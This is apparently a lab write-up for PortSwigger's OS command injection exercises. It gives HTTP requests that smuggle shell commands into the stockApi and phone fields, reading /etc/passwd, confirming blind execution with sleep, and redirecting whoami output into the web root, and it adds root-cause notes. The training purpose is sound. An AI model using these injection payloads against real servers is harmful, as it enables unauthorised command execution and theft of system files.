# OS Command Injection - PortSwigger Web Security Academy

![Command Injection](images/overview/command-injection.png)

﷽

## Concept

OS command injection allows executing arbitrary OS commands on the server. Occurs when user input is passed unsanitized to system shell (`system()`, `exec()`, `popen()`). Impact: file read, data exfiltration, internal pivoting, full compromise. Prevention: avoid shell execution of user input, use safe APIs, strict validation, least privileges.

---

<details>
<summary>1. OS command injection, simple case</summary>

**Screenshots:**

![Product page stock check](images/01-os-command-injection-simple-case/01-product-page-stock-check.png)
![Burp stock request response](images/01-os-command-injection-simple-case/02-burp-stock-request-response.png)
![Test pipe character syntax error](images/01-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)
![Command injection etc passwd](images/01-os-command-injection-simple-case/04-command-injection-etc-passwd.png)
![Completed](images/01-os-command-injection-simple-case/05-completed.png)
![Product page overview](images/01-os-command-injection-simple-case/06-product-page-overview.png)

Endpoint: `POST /product/stock`. User input passed to shell.

**Payloads:**

```http
# Test injection (pipe char → syntax error)
POST /product/stock HTTP/2
stockApi=example.com|id

# Read /etc/passwd
POST /product/stock HTTP/2
stockApi=example.com; cat /etc/passwd

# Alternative metacharacters
stockApi=example.com & cat /etc/passwd
stockApi=example.com && cat /etc/passwd
stockApi=example.com || cat /etc/passwd
stockApi=example.com; cat /etc/passwd;
```

Response returns `/etc/passwd` contents.

Root cause: `stockApi` parameter concatenated into shell command without sanitization.

</details>

---

<details>
<summary>2. Blind OS command injection with time delays</summary>

**Screenshots:**

![Feedback page](images/02-blind-time-delays/01-feedback-page.png)
![Burp normal feedback submit](images/02-blind-time-delays/02-burp-normal-feedback-submit.png)
![Test injection sleep 10](images/02-blind-time-delays/03-test-injection-sleep-10.png)
![Test injection sleep 10 spaced](images/02-blind-time-delays/04-test-injection-sleep-10-spaced.png)
![Response 10 sec delay](images/02-blind-time-delays/05-response-10-sec-delay.png)
![Completed](images/02-blind-time-delays/06-completed.png)

Endpoint: `POST /feedback/submit`. No output returned → time-based blind.

**Payloads:**

```http
# Confirm injection with sleep
POST /feedback/submit HTTP/2
email=test@example.com&message=test&name=test&phone=123; sleep 10

# Alternative (space encoding)
email=test@example.com&message=test&name=test&phone=123%20;%20sleep%2010

# Response delay ~10 seconds confirms blind RCE
```

Root cause: Feedback form input passed to shell; no output, but time delay confirms execution.

</details>

---

<details>
<summary>3. Blind OS command injection with output redirection</summary>

**Screenshots:**

![Feedback page](images/03-blind-output-redirection/01-feedback-page.png)
![Burp normal feedback submit](images/03-blind-output-redirection/02-burp-normal-feedback-submit.png)
![Test injection sleep 10](images/03-blind-output-redirection/03-test-injection-sleep-10.png)
![Test injection sleep 10 v2](images/03-blind-output-redirection/04-test-injection-sleep-10-v2.png)
![Response 10 sec delay](images/03-blind-output-redirection/05-response-10-sec-delay.png)
![Injection whoami redirect](images/03-blind-output-redirection/06-injection-whoami-redirect.png)
![Get redirected output whoami](images/03-blind-output-redirection/07-get-redirected-output-whoami.png)
![Injection cat etc passwd redirect](images/03-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)
![Get redirected etc passwd](images/03-blind-output-redirection/09-get-redirected-etc-passwd.png)
![Completed](images/03-blind-output-redirection/10-completed.png)
![Burp whoami request](images/03-blind-output-redirection/11-burp-whoami-request.png)
![Burp cat etc passwd request](images/03-blind-output-redirection/12-burp-cat-etc-passwd-request.png)
![Completed confirmation](images/03-blind-output-redirection/13-completed-confirmation.png)

Endpoint: `POST /feedback/submit`. Blind → redirect output to web-accessible file.

**Payloads:**

```http
# Confirm with sleep
POST /feedback/submit HTTP/2
email=test@example.com&message=test&name=test&phone=123; sleep 10
# ~10 second delay

# Execute whoami, redirect to web root
POST /feedback/submit HTTP/2
email=test@example.com&message=test&name=test&phone=123; whoami > /var/www/images/imoon07.txt

# Retrieve output
GET /image?filename=imoon07.txt HTTP/2
# Response: www-data

# Read /etc/passwd via redirection
POST /feedback/submit HTTP/2
email=test@example.com&message=test&name=test&phone=123; cat /etc/passwd > /var/www/images/21.jpg

# Retrieve
GET /image?filename=21.jpg HTTP/2
# Response: /etc/passwd contents
```

Root cause: Blind command injection + writable web root allows output redirection and retrieval.

</details>

---

<details>
<summary>4. Blind OS command injection with out-of-band interaction</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>

---

<details>
<summary>5. Blind OS command injection with out-of-band data exfiltration</summary>

**Screenshots:**

*No screenshots available yet for this section, maybe next time*

</details>